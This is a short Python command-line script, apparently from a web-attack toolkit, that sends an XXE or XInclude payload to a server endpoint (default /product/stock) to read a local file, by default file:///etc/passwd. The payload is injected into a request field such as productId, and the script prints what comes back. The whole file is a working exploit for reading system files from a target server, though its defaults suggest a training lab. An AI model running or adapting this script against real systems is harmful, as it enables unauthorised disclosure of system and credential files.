#!/usr/bin/env python3
import argparse

from ..client import base_parser
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--file", default="file:///etc/passwd")
    ap.add_argument("--body")
    ap.add_argument("--tag", default="productId")
    ap.add_argument("--vector", choices=["entity", "xinclude"], default="entity")
    args = ap.parse_args()
    if args.vector == "entity":
        xml = args.body or vectors.XML
        body = vectors.doctype(vectors.set_tag(xml, args.tag, "&xxe;"), vectors.ENTITY.format(uri=args.file))
        text = vectors.send(args.url, args.path, body, session=args.session)
    else:
        form = args.body or vectors.FORM
        body = vectors.set_field(form, args.tag, vectors.XINCLUDE.format(uri=args.file))
        text = vectors.send(args.url, args.path, body, session=args.session, form=True)
    print(text)


if __name__ == "__main__":
    main()
